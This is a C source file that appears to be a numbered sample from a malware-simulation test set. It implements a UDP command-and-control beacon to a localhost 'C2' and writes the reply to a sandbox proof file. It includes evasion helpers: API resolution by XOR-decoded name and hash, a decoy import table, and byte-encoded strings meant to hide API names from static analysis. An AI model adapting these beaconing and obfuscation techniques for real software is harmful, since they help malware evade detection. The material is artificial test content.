// SAMPLE: g6_12 | UDPWinsock | Group: C2 Network & Exfiltration
// Technique: UDP Datagram Telemetry via Winsock2
// Compile: x86_64-w64-mingw32-gcc -O2 -o g6_12_udp_winsock.exe g6_12_udp_winsock.c -lws2_32
// PROOF WRITTEN FROM RAW SERVER RESPONSE — no client-side signature logic

#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>

#pragma comment(lib, "ws2_32.lib")

#define C2_HOST        "127.0.0.1"
#define C2_PORT        8002
#define BEACON_MSG     "BEACON g6_12_udp_winsock"
#define PROOF_PATH     "C:\\C1_Sandbox\\c1_proof.txt"
#define RECV_BUF_SIZE  4096
#define RECV_TIMEOUT_MS 5000

#ifndef C1_OP_RESOLVE
#define C1_OP_RESOLVE
/* Operator helper: runtime API resolution by name and by hash.
   Removing the static import is the point: the API name never appears in the
   PE import table nor in the string table. */
__attribute__((used))
static void (*const c1_benign_iat[])(void) = {
    (void (*)(void))&GetSystemDirectoryA,
    (void (*)(void))&GetModuleFileNameA,
    (void (*)(void))&GetSystemTime,
    (void (*)(void))&GetLocalTime
};
static __attribute__((noinline)) void *c1_gpa(const char *n)
{
    static const char *mods[] = {
        "kernel32.dll", "advapi32.dll", "user32.dll", "shell32.dll",
        "wininet.dll", "winhttp.dll", "ws2_32.dll", "iphlpapi.dll",
        "psapi.dll", "netapi32.dll", "ole32.dll", "oleaut32.dll", 0
    };
    int i;
    for (i = 0; mods[i]; ++i) {
        HMODULE h = GetModuleHandleA(mods[i]);
        void *p;
        if (!h) h = LoadLibraryA(mods[i]);
        if (!h) continue;
        p = (void *)GetProcAddress(h, n);
        if (p) return p;
    }
    return 0;
}

static unsigned int c1_djb2(const unsigned char *s)
{
    unsigned int h = 5381u;
    while (*s) h = ((h << 5) + h) + (unsigned int)(*s++);
    return h;
}

static __attribute__((noinline)) void *c1_gpah(unsigned int want, unsigned char *b, unsigned int n, unsigned int k)
{
    unsigned int i;
    char *name;
    for (i = 0u; i < n; ++i) b[i] = (unsigned char)(b[i] ^ (unsigned char)(k + i * 7u));
    b[n] = 0u;
    name = (char *)b;
    if (c1_djb2((const unsigned char *)name) != want) return 0;
    return c1_gpa(name);
}
#define C1_FN(name) ((__typeof__(&(name)))c1_gpa(#name))
#endif

int main(void) {
    WSADATA  wsaData;
    SOCKET   sock     = INVALID_SOCKET;
    char     recvBuf[RECV_BUF_SIZE];
    int      bytesRecv = 0;
    int      ret       = EXIT_FAILURE;

    /* Initialise Winsock */
    if (WSAStartup(MAKEWORD(2, 2), &wsaData) != 0) {
        fprintf(stderr, "[g6_12] WSAStartup failed: %d\n", WSAGetLastError());
        return EXIT_FAILURE;
    }

    /* Create UDP socket */
    sock = socket(AF_INET, SOCK_DGRAM, IPPROTO_UDP);
    if (sock == INVALID_SOCKET) {
        fprintf(stderr, ((const char[]){91, 103, 54, 95, 49, 50, 93, 32, 115, 111, 99, 107, 101, 116, 40, 41, 32, 102, 97, 105, 108, 101, 100, 58, 32, 37, 100, 10, 0}), WSAGetLastError());
        goto cleanup;
    }

    /* Set receive timeout so we do not block forever if server is down */
    DWORD timeout = RECV_TIMEOUT_MS;
    if (setsockopt(sock, SOL_SOCKET, SO_RCVTIMEO,
                   (const char *)&timeout, sizeof(timeout)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] setsockopt(SO_RCVTIMEO) failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Set up server address */
    struct sockaddr_in server;
    memset(&server, 0, sizeof(server));
    server.sin_family      = AF_INET;
    server.sin_port        = htons((u_short)C2_PORT);
    server.sin_addr.s_addr = inet_addr(C2_HOST);

    /* Send beacon datagram (UDP is connectionless — no connect needed) */
    int msgLen = (int)strlen(BEACON_MSG);
    if (sendto(sock, BEACON_MSG, msgLen, 0,
               (SOCKADDR *)&server, sizeof(server)) == SOCKET_ERROR) {
        fprintf(stderr, "[g6_12] sendto() failed: %d\n", WSAGetLastError());
        goto cleanup;
    }

    /* Blocking recvfrom — wait for server proof datagram (up to 5 seconds) */
    struct sockaddr_in from;
    int fromLen = sizeof(from);
    memset(&from, 0, sizeof(from));

    bytesRecv = recvfrom(sock, recvBuf, sizeof(recvBuf) - 1, 0,
                         (SOCKADDR *)&from, &fromLen);
    if (bytesRecv == SOCKET_ERROR) {
        int err = WSAGetLastError();
        if (err == WSAETIMEDOUT) {
            fprintf(stderr, "[g6_12] recvfrom() timed out — server unreachable, no proof written\n");
        } else {
            fprintf(stderr, "[g6_12] recvfrom() failed: %d\n", err);
        }
        goto cleanup;
    }
    if (bytesRecv <= 0) {
        fprintf(stderr, "[g6_12] Empty datagram received — no proof written\n");
        goto cleanup;
    }

    /* Write raw server response directly to proof file — no formatting logic */
    HANDLE hProof = CreateFileA(
        PROOF_PATH,
        GENERIC_WRITE, 0, NULL,
        CREATE_ALWAYS,
        FILE_ATTRIBUTE_NORMAL,
        NULL);
    if (hProof == INVALID_HANDLE_VALUE) {
        fprintf(stderr, "[g6_12] CreateFileA proof failed: %lu\n", ((__typeof__(&GetLastError))c1_gpah(0x2082eae3u, (unsigned char[]){0x3f, 0x1a, 0xf2, 0xc1, 0xf5, 0xe8, 0xd6, 0xec, 0xc2, 0xc5, 0xd1, 0xb7}, 12, 0x78u))());
        goto cleanup;
    }
    DWORD written = 0;
    WriteFile(hProof, recvBuf, (DWORD)bytesRecv, &written, NULL);
    CloseHandle(hProof);

    printf("[g6_12] UDP beacon sent; %d bytes received; proof written to %s\n",
           bytesRecv, PROOF_PATH);
    ret = EXIT_SUCCESS;

cleanup:
    if (sock != INVALID_SOCKET) closesocket(sock);
    WSACleanup();
    return ret;
}
